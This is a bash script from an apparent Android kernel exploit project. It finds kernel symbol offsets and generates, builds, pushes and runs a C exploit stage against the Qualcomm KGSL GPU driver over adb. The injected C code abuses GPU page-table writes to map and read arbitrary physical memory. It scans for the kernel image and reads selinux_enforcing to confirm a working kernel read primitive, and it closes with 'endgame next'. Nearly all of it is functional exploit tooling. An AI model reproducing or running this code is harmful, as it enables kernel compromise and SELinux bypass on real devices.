#!/usr/bin/env bash
# Locate the running kernel image empirically: scan 2MB-aligned physical bases
# for the "Linux version 3.18.71..." banner at base+off_in_image, then read
# selinux_enforcing two ways:
#   (a) base + (selinux_VA - KIMAGE_VADDR)         [if the symbol base is right]
#   (b) banner_PA + (selinux_VA - linux_banner_VA) [base-guess independent]
# Expected winner: value 00000001.
#
# Usage: bash tools/kgsl_scan_banner.sh
set -u
cd "$(dirname "$0")/.." || exit 1
NDK_BIN=/home/dev/cdda-bb/tc/android-ndk-r19c/toolchains/llvm/prebuilt/linux-x86_64/bin
CC="$NDK_BIN/armv7a-linux-androideabi27-clang"
NM="$NDK_BIN/llvm-nm"
SRC_IN=tools/kgsl-a64-kread3.c
SRC_OUT=tools/kgsl-a64-scan.c
BIN=/tmp/kgsl-a64-scan
CON=/tmp/scan.console
IMAGE=/tmp/kone/Image
ELF=/tmp/kone/vmlinux.elf
KIMAGE=0xffffffc000080000

[ -f "$SRC_IN" ] || { echo "[-] missing $SRC_IN"; exit 1; }
[ -f "$IMAGE" ]  || { echo "[-] missing $IMAGE (decompressed kernel Image)"; exit 1; }
[ -f "$ELF" ]    || { echo "[-] missing $ELF"; exit 1; }

echo "[*] locating banner offset in $IMAGE"
LINE=$(grep -abo "Linux version 3.18.71" "$IMAGE" | head -1)
[ -n "$LINE" ] || { echo "[-] banner string not found in Image"; exit 1; }
OFF_STR=${LINE%%:*}
echo "    off_in_image=$OFF_STR"

echo "[*] symbols"
BANNER_VA=$($NM "$ELF" 2>/dev/null | awk '$3=="linux_banner"{print $1; exit}')
SEL_VA=$($NM "$ELF" 2>/dev/null | awk '$3=="selinux_enforcing"{print $1; exit}')
[ -n "$BANNER_VA" ] || { echo "[-] linux_banner symbol not found"; exit 1; }
[ -n "$SEL_VA" ]    || { echo "[-] selinux_enforcing symbol not found"; exit 1; }
echo "    linux_banner=$BANNER_VA  selinux_enforcing=$SEL_VA"

read SEL_OFF SEL_DELTA <<EOF
$(python3 -I -c 'import sys; sel=int(sys.argv[1],16); ban=int(sys.argv[2],16); kim=int(sys.argv[3],16); print(hex(sel-kim), sel-ban)' "$SEL_VA" "$BANNER_VA" "$KIMAGE")
EOF
echo "    sel_off_from_kimage=$SEL_OFF  sel_delta_from_banner=$SEL_DELTA"

echo "[*] generating $SRC_OUT"
python3 -I - "$SRC_IN" "$SRC_OUT" "$OFF_STR" "$SEL_OFF" "$SEL_DELTA" <<'PY'
import sys
src,dst,off,soff,sdelta = sys.argv[1],sys.argv[2],sys.argv[3],sys.argv[4],sys.argv[5]
s=open(src).read()
a_anchor='    int ec=-1; for(int e=0;e<512;e++){ if(pg[e*2]==0 && pg[e*2+1]==0){ ec=e; break; } }'
b_anchor='    park_forever("kernel read test done");'
a=s.index(a_anchor); b=s.index(b_anchor)
block='''    /* empirical image finder: scan 2MB-aligned bases for the version banner */
    static const unsigned long OFF_STR=%sUL;
    static const long SEL_OFF=%s;
    static const long SEL_DELTA=%s;
    int slots[400], nsl=0;
    for(int e=0;e<512 && nsl<400;e++) if(pg[e*2]==0 && pg[e*2+1]==0) slots[nsl++]=e;
    unsigned long blist[128]; int nb=0;
    /* high range only: 0x40CD0000 etc. is XPU-protected (read panics) */
    for(unsigned long b=0x80000000UL;b<0x90000000UL;b+=0x200000UL) blist[nb++]=b;
    printf("[7] scan nb=%%d off=%%lx sel_off=%%lx delta=%%ld\\n",nb,OFF_STR,SEL_OFF,SEL_DELTA);
    int found=-1, sidx=0; unsigned long foundB=0, foundPA=0; int foundSlot=-1;
    for(int i=0;i<nb && sidx<nsl && found<0;i++){
        unsigned long B=blist[i]; unsigned long PA=B+OFF_STR;
        uint32_t lo=(uint32_t)((PA&0xFFFFF000UL)|(alo&0xFFFu));
        int sl=slots[sidx++];
        gw32(gpage+(uint64_t)sl*8u, lo, 0xB000u+(uint32_t)(i&0x7f));
        gw32(gpage+(uint64_t)sl*8u+4u, ahi, 0xB100u+(uint32_t)(i&0x7f));
        if((i&7)==0) SETTLE();
        uint32_t v=guarded_rd((unsigned long)(rb+(unsigned long)sl*0x1000+(PA&0xFFFUL)));
        gw32(gpage+(uint64_t)sl*8u, 0u, 0xB200u+(uint32_t)(i&0x7f));
        gw32(gpage+(uint64_t)sl*8u+4u, 0u, 0xB300u+(uint32_t)(i&0x7f));
        if(v==0x756e694cUL){ found=i; foundB=B; foundPA=PA; foundSlot=sl;
            printf("[7] BANNER base=%%lx pa=%%lx slot=%%d\\n",B,PA,sl); }
        if((i&15)==15){ printf("[7p] %%d/%%d\\n",i+1,nb); fflush(0); }
    }
    if(found<0){ printf("[7] banner NOT found in scan range\\n"); }
    else {
        unsigned long cands[2]; const char *cn[2]={"via_kimage","via_banner"};
        cands[0]=(unsigned long)((long)foundB+SEL_OFF);
        cands[1]=(unsigned long)((long)foundPA+SEL_DELTA);
        for(int k=0;k<2 && sidx<nsl;k++){
            unsigned long PA2=cands[k];
            uint32_t lo2=(uint32_t)((PA2&0xFFFFF000UL)|(alo&0xFFFu));
            int sl=slots[sidx++];
            gw32(gpage+(uint64_t)sl*8u, lo2, 0xC000u+(uint32_t)k);
            gw32(gpage+(uint64_t)sl*8u+4u, ahi, 0xC100u+(uint32_t)k);
            SETTLE();
            uint32_t sv=guarded_rd((unsigned long)(rb+(unsigned long)sl*0x1000+(PA2&0xFFFUL)));
            printf("[7] %%s selinux pa=%%lx val=%%08x %%s\\n",cn[k],PA2,sv,(sv==1)?"KREAD-OK":"-");
            gw32(gpage+(uint64_t)sl*8u, 0u, 0xC200u+(uint32_t)k);
            gw32(gpage+(uint64_t)sl*8u+4u, 0u, 0xC300u+(uint32_t)k);
        }
    }
    SETTLE();
''' % (off, soff, sdelta)
s=s[:a]+block+s[b:]
open(dst,'w').write(s)
print("scan generated")
PY
[ $? -eq 0 ] || { echo "[-] generation failed"; exit 1; }

echo "[*] building $BIN"
"$CC" -static -O2 -w -o "$BIN" "$SRC_OUT" || { echo "[-] build failed"; exit 1; }
ls -l "$BIN" || exit 1

echo "[*] wait for device"
adb wait-for-device || { echo "[-] no device"; exit 1; }

for TRY in 1 2 3; do
    echo "[*] attempt $TRY: reboot for clean KGSL"
    adb reboot || true
    adb wait-for-device || { echo "[-] device did not return"; exit 1; }
    adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 60 ]; do sleep 2; i=$((i+1)); done; echo booted' || true

    adb push "$BIN" /data/local/tmp/ >/dev/null || { echo "[-] push failed"; exit 1; }
    : > "$CON"
    echo "[*] attempt $TRY: run (foreground, 180 s cap)"
    timeout 180 adb shell "chmod 755 /data/local/tmp/kgsl-a64-scan; env ALIAS=1 /data/local/tmp/kgsl-a64-scan" 2>&1 | tee "$CON"

    if grep -q "KREAD-OK" "$CON"; then echo "[+] KREAD-OK on attempt $TRY"; break; fi
    if grep -q "\[7\] BANNER" "$CON"; then echo "[+] banner found on attempt $TRY"; break; fi
    echo "[-] attempt $TRY died early; last lines:"
    tail -5 "$CON" || true
    sleep 3
done

echo
echo "[*] results:"
grep -E "^\[7\]|^\[7p\]|KREAD" "$CON" | tail -20
echo
echo "[i] KREAD-OK val=00000001 => image base found; endgame next."
